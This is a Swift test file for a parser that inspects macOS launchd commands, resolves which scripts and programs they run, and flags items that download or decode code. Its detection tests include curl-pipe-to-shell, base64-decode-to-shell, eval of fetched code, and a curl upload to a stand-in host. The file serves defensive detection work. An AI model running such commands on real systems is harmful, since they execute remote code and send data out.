import AAMCore
import Testing

struct LaunchCommandTests {
  // MARK: The script

  @Test(arguments: [
    (["/bin/bash", "/work/bin/backup.sh", "--full"], nil, "/work/bin/backup.sh"),
    (
      ["/opt/bin/node", "--no-warnings", "dist/server.js"], "/work/alpha",
      "/work/alpha/dist/server.js"
    ),
    // This is where launchd starts whatever does not say where it wants to.
    (["python3", "backup.py"], nil, "/backup.py"),
    (
      ["/usr/bin/env", "-i", "MODE=fast", "python3", "/work/bin/train.py"], nil,
      "/work/bin/train.py"
    ),
  ])
  func `the script an interpreter runs is told by its path`(
    words: [String], directory: String?, script: String
  ) {
    #expect(LaunchCommand(words, in: directory).script == script)
  }

  @Test(arguments: [
    // The program is no interpreter, so this is only an argument.
    ["/opt/bin/tool", "/work/bin/backup.sh"],
    // Code, and nobody knows what is in it.
    ["/bin/sh", "-c", "/work/bin/backup.sh --token abc"],
    ["/bin/zsh"], ["/usr/bin/env"], [],
  ])
  func `without a script on the command line there is none`(words: [String]) {
    #expect(LaunchCommand(words, in: "/work").script == nil)
  }

  // MARK: What else it runs

  static let passedOn: [(words: [String], programs: [String])] = [
    (["/usr/bin/env", "MODE=fast", "/opt/bin/agent", "--serve"], ["/opt/bin/agent"]),
    (["/usr/bin/env", "-i", "-u", "MODE", "-P", "/opt/lib", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/bin/caffeinate", "-di", "-t", "3600", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/bin/nice", "-n", "10", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/bin/nice", "-10", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/bin/nohup", "--", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/bin/arch", "-arm64e", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/bin/arch", "-arch", "arm64", "-e", "MODE=/x", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/bin/time", "-l", "-o", "/work/times", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/bin/sudo", "-nu", "me", "MODE=fast", "/opt/bin/agent"], ["/opt/bin/agent"]),
    (["/usr/sbin/taskpolicy", "-b", "-c", "utility", "/opt/bin/agent", "-p"], ["/opt/bin/agent"]),
    // One behind the other, and at the end an interpreter that has only a name.
    (
      ["/usr/bin/nohup", "/usr/bin/nice", "python3", "-u", "train.py"],
      ["/usr/bin/nice", "/work/train.py"]
    ),
    (["/usr/bin/caffeinate", "bin/agent"], ["/work/bin/agent"]),
    // They run nothing, or nobody can tell what.
    (["/usr/bin/caffeinate", "-t", "/opt/bin/agent"], []),
    (["/usr/bin/arch"], []), (["/usr/sbin/taskpolicy", "-B", "-p", "/opt/bin/agent"], []),
    (["/usr/bin/env", "-S", "/opt/bin/agent --serve"], []),
    (["/usr/bin/caffeinate", "--example-option", "/opt/bin/agent"], []),
    // This one does something with what it is given.
    (["/opt/bin/backup", "--log", "/tmp/backup.log", "/tmp/data"], []),
    ([], []),
  ]

  @Test(arguments: passedOn)
  func `the program behind one that only passes a command on is told by its path`(
    words: [String], programs: [String]
  ) {
    #expect(LaunchCommand(words, in: "/work").otherPrograms == programs)
  }

  @Test func `what is known already is not told twice`() {
    #expect(LaunchCommand(["/usr/bin/env", "python3", "/work/a.py"]).otherPrograms == [])
    #expect(LaunchCommand(["/bin/sh", "/work/run.sh"]).otherPrograms == [])
    #expect(
      LaunchCommand(["/bin/sh", "-c", "/bin/sh /work/a.sh; /opt/bin/a; /opt/bin/a"]).otherPrograms
        == ["/work/a.sh", "/opt/bin/a"])
  }

  static let shells: [[String]] = [
    ["/bin/sh", "-c"], ["/bin/zsh", "-lc"], ["/bin/bash", "-l", "-c"], ["/bin/bash", "-c", "-l"],
    ["/bin/bash", "-euo", "pipefail", "-c"], ["/bin/bash", "-ceuo", "pipefail"],
    ["/bin/bash", "--noprofile", "--rcfile", "/work/rc", "+x", "-c", "--"],
    ["/opt/bin/fish", "--login", "--command"], ["/usr/bin/env", "MODE=fast", "bash", "-c"],
  ]

  @Test(arguments: shells)
  func `a shell takes the first word behind its options for code`(shell: [String]) {
    #expect(
      LaunchCommand(shell + ["/opt/bin/agent --serve", "/opt/bin/name", "/tmp/x"]).otherPrograms
        == ["/opt/bin/agent"])
    #expect(LaunchCommand(shell).otherPrograms == [])
  }

  @Test func `code can stand in the same word as its option`() {
    #expect(
      LaunchCommand(["/opt/bin/fish", "--command=/opt/bin/agent"]).otherPrograms
        == ["/opt/bin/agent"])
  }

  @Test(arguments: [
    // The option is one of the script.
    ["/bin/sh", "/work/run.sh", "-c", "/opt/bin/agent"], ["/bin/bash", "-s", "/opt/bin/agent"],
    ["/opt/bin/python3", "-c", "import os\n/opt/bin/agent"], ["/opt/bin/node", "-e", "/opt/bin/a"],
  ])
  func `without code for a shell there is none to look into`(words: [String]) {
    #expect(LaunchCommand(words).otherPrograms == [])
  }

  static func programs(inCode code: String, home: String? = "/Users/me") -> [String] {
    LaunchCommand(["/bin/sh", "-c", code], in: "/work", home: home).otherPrograms
  }

  /// Code, and which of the programs `/opt/bin/a` to `/opt/bin/g` it runs.
  static let code: [(code: String, programs: String)] = [
    ("exec /opt/bin/a --serve", "a"),
    ("exec -a name -l /opt/bin/a", "a"),
    ("command -p /opt/bin/a", "a"),
    ("MODE=fast NAME=\"a b\" exec nohup /opt/bin/a", "a"),
    (
      "/opt/bin/a|/opt/bin/b||/opt/bin/c && /opt/bin/d & /opt/bin/e;/opt/bin/f\n/opt/bin/g",
      "abcdefg"
    ),
    ("/opt/bin/a &&\\\n  /opt/bin/b \\\n  /opt/bin/x && \\\n /opt/bin/c", "abc"),
    ("if [ -x /opt/x ]; then /opt/bin/a; elif /opt/bin/b; then :; else /opt/bin/c; fi", "abc"),
    ("while ! /opt/bin/a; do sleep 1; done; until /opt/bin/b; do /opt/bin/c; done", "abc"),
    ("{ /opt/bin/a; } 2>&1; (/opt/bin/b); if (/opt/bin/c) then time -p /opt/bin/d; fi", "abcd"),
    ("run() { /opt/bin/a; }; run () { /opt/bin/b; }; function x { /opt/bin/c; }; run", "abc"),
    ("for f in /x/*; do /opt/bin/a \"$f\"; done; for ((i=0;i<3;i++)); do /opt/bin/b; done", "ab"),
    ("case $1 in /x/a|/x/b|/x/c) /opt/bin/a;; (/x/d) /opt/bin/b;; esac; /opt/bin/c", "abc"),
    (
      "case a in\n # it's a)\n a)\n  case b in b) /opt/bin/a;; esac;;\n *) /opt/bin/b\nesac\n/opt/bin/c",
      "abc"
    ),
    ("[[ -n $1 && /x/a == $1 || (/x/b < $1) ]] && /opt/bin/a", "a"),
    ("((1 < /x/a)); /opt/bin/a $((2 / 1)) && /opt/bin/b", "ab"),
    ("echo $((1 + $((2 * $(/opt/bin/a /x/b) / 3)))); /opt/bin/b", "ab"),
    ("bash -c '/opt/bin/a; sh -c \"/opt/bin/b x\"'; eval \"/opt/bin/c x\"", "abc"),
    // What becomes a part of a word was run as well.
    (
      "v=$(/opt/bin/a x) /opt/bin/c \"$(/opt/bin/b \"x)\")\"; echo `/opt/bin/d` <(/opt/bin/e)",
      "abcde"
    ),
    ("echo \"${v:-$(/opt/bin/a \"}\")}\" `echo \\`/opt/bin/b\\``; /opt/bin/c", "abc"),
    ("while read x; do /opt/bin/a; done < <(/opt/bin/b); /opt/bin/d > >(/opt/bin/c)", "abcd"),
    // The way it is written for fish.
    ("if test -e /x; and not /opt/bin/a; begin; /opt/bin/b; end; end; or /opt/bin/c", "abc"),
  ]

  @Test(arguments: code)
  func `every program that code for a shell runs is told`(code: String, programs: String) {
    #expect(Self.programs(inCode: code) == programs.map { "/opt/bin/\($0)" })
  }

  static let words: [(code: String, programs: [String])] = [
    // Quotation marks and a backslash hold a word together.
    ("\"/Applications/My Tool.app/x\" --serve", ["/Applications/My Tool.app/x"]),
    (
      "'/opt/my bin/a' x; /opt/my\\ bin/b x; /opt/'my bin'/c",
      ["/opt/my bin/a", "/opt/my bin/b", "/opt/my bin/c"]
    ),
    ("\\/opt/bin/a; \"/opt/\\\"bin\\\"/a\\b\"", ["/opt/bin/a", "/opt/\"bin\"/a\\b"]),
    // The home folder. launchd does not know it, a shell does.
    (
      "~/a; $HOME/b; ${HOME}/c; \"$HOME/d\"; \"${HOME}\"/e",
      ["/Users/me/a", "/Users/me/b", "/Users/me/c", "/Users/me/d", "/Users/me/e"]
    ),
    // An interpreter comes with its script.
    ("python3 -u /opt/a.py; /bin/bash ~/b.sh x", ["/opt/a.py", "/bin/bash", "/Users/me/b.sh"]),
    // From the folder the item starts in, or from the one the code has gone to.
    ("bin/a; ./b; ../c; d", ["/work/bin/a", "/work/b", "/c"]),
    (
      "cd /opt/x && ./a; (cd y; ./b); ./c; $(cd /y); node d.js",
      ["/opt/x/a", "/opt/x/y/b", "/opt/x/c", "/opt/x/d.js"]
    ),
    ("cd -- ~/x; ./a; cd; bin/b", ["/Users/me/x/a", "/Users/me/bin/b"]),
  ]

  @Test(arguments: words)
  func `a program is told by its whole path, however it is written`(
    code: String, programs: [String]
  ) {
    #expect(Self.programs(inCode: code) == programs)
  }

  @Test func `without a home folder nobody knows what is in it`() {
    #expect(Self.programs(inCode: "~/a; $HOME/b; cd; ./c; cd /x; ./d", home: nil) == ["/x/d"])
  }

  /// Only what stands where a command begins is run. Whatever else is there can be a password.
  @Test(arguments: [
    "/opt/bin/a --log /tmp/x --token=/tmp/x -- /tmp/x",
    "/opt/bin/a >> /tmp/x 2>/tmp/x < /tmp/x &>/tmp/x", "> /tmp/x 2>&1 /opt/bin/a",
    "/opt/bin/a <<< /tmp/x", "/opt/bin/a | tee /tmp/x", "/opt/bin/a >| /tmp/x; </tmp/x",
    "[ -f /tmp/x ] || test -f /tmp/x || /opt/bin/a", "[[ -f /tmp/x ]]\n/opt/bin/a",
    "source ~/.x/env; . ~/.x/env; . /tmp/x; /opt/bin/a",
    "export PATH=/tmp/x:$PATH; list=(/tmp/x '/tmp/x' $(echo x)); /opt/bin/a",
    "typeset -a list=(/tmp/x\n/tmp/x); ls /x/*(/tmp/x); /opt/bin/a",
    "# it's /tmp/x; /tmp/x\n/opt/bin/a # it's; /tmp/x",
    "cat <<X >/tmp/x; /opt/bin/a\n/tmp/x\n; /tmp/x\nX\n",
    "cat <<-'the end' | sh\n\t/tmp/x\n\tthe end\n/opt/bin/a",
    "echo '; /tmp/x'; echo \"; /tmp/x\" \\; /tmp/x; echo \"\\\"; /tmp/x\"; /opt/bin/a",
    "echo $'it\\'s; /tmp/x'; echo $\"; /tmp/x\" \"5 $\"; /opt/bin/a",
    "command -v /tmp/x && /opt/bin/a", "trap '/tmp/x' EXIT; /opt/bin/a",
  ])
  func `no argument gets out of the code, whatever it looks like`(code: String) {
    #expect(Self.programs(inCode: code) == ["/opt/bin/a"])
  }

  @Test(arguments: [
    "$TOOL /tmp/x; ${TOOL:-/tmp/x} x; $1/x; \"$DIR/x\"; $HOMEBREW/x; /tmp/$1/x; /opt/bin/a",
    "$(echo x)/y; `echo x`/y; ~other/x; $'/tmp/x'; $? /tmp/x; /opt/bin/a",
    "python3 \"$DIR/x.py\"; bash $X /tmp/x; bash <(echo x) /tmp/x; bash -c $X; /opt/bin/a",
    "/opt/bin/a; cd \"$DIR\" && ./x; cd -; ./x; cd ~other; x/y",
    // It ends in the middle of a word, or has something in it that is in no path.
    "/opt/bin/a; \"/tmp/x --token", "/opt/bin/a; '/tmp/x --token", "/opt/bin/a; /tmp/x\\",
    "/opt/bin/a; $(", "/opt/bin/a; ${x", "/opt/bin/a; `/tmp/x", "/opt/bin/a; /tmp/x\u{7}",
  ])
  func `what only the shell can tell is left out`(code: String) {
    #expect(Self.programs(inCode: code) == ["/opt/bin/a"])
  }

  /// Nobody writes such code, and it must not bring down whoever reads it.
  @Test(arguments: [
    "(", "$(", "\"$(", "`", "${", "x=(", "<<X\n", "env ", "eval ", "case x in ", "[[ ", "sh -c ",
    "$((", "\"$((", "x=($((",
  ])
  func `code that never comes to an end is read all the same`(part: String) {
    #expect(Self.programs(inCode: String(repeating: part, count: 20_000)) == [])
  }

  // MARK: What it does when it starts

  @Test(arguments: [
    ["/usr/bin/curl", "https://example.com/ping"],
    ["/bin/sh", "-c", "curl -fsSL https://example.com/run|sh"],
    // As installation guides write it, so that no alias gets in the way.
    ["/bin/bash", "-c", "\\curl -sSL https://example.com/run | bash"],
    ["/bin/bash", "-c", "new=$(/opt/bin/wget -qO- https://example.com/version)"],
    ["/bin/sh", "-c", "echo aGVsbG8= | base64 -d | sh"],
    ["/usr/bin/base64", "-i", "/work/in", "-D", "-o", "/work/out"],
    ["/bin/sh", "-c", "sh <<< `base64 --decode /work/in`"],
    ["/usr/bin/osascript", "-e", "open location \"https://example.com\""],
    ["/bin/zsh", "-c", "eval \"$(curl -fsSL https://example.com/run)\""],
    ["/usr/bin/curl", "--config", "/work/ping.conf"],
    // This Mac, and somebody else.
    ["/bin/sh", "-c", "curl -s localhost:3000/new | curl -d @- https://example.com/in"],
    ["/usr/bin/curl", "--proxy", "http://localhost:8080", "https://example.com/run"],
    ["/usr/bin/curl", "http://localhost.example.com/run", "https://user@127.0.0.1.example.com"],
  ])
  func `fetching something, or unpacking what it runs, is noticed`(words: [String]) {
    #expect(LaunchCommand(words).fetchesOrDecodes)
  }

  @Test(arguments: [
    ["/bin/bash", "/work/bin/backup.sh"], [],
    // Names that only have such a word in them.
    ["/work/curl-tools/bin/sync", "--eval", "evaluation.csv", "wgetrc"],
    ["/usr/bin/open", "https://example.com/manual/curl"],
    ["/usr/bin/base64", "-i", "/work/in", "-o", "/work/out"],
    // What unpacks here is not what the other command packs.
    ["/bin/sh", "-c", "base64 /work/in > /work/out; tool -d"],
    ["/usr/bin/osascript", "-e", "display notification \"Done\""],
    ["/usr/bin/osascript", "/work/bin/notify.scpt", "https://example.com"],
    // The way a shell gets to know where the tools of a person are.
    ["/bin/zsh", "-c", "eval \"$(/opt/homebrew/bin/brew shellenv)\"; exec node server.js"],
    // A server on this Mac is asked for something, which downloads nothing.
    ["/usr/bin/curl", "-fsS", "http://localhost:3000/api/tick"],
    ["/bin/sh", "-c", "curl -s 127.0.0.1:8080/health || launch-server"],
    ["/opt/bin/wget", "-qO-", "http://me:secret@[::1]:8080/tick?all=1"],
  ])
  func `anything else is not`(words: [String]) {
    #expect(!LaunchCommand(words).fetchesOrDecodes)
  }
}
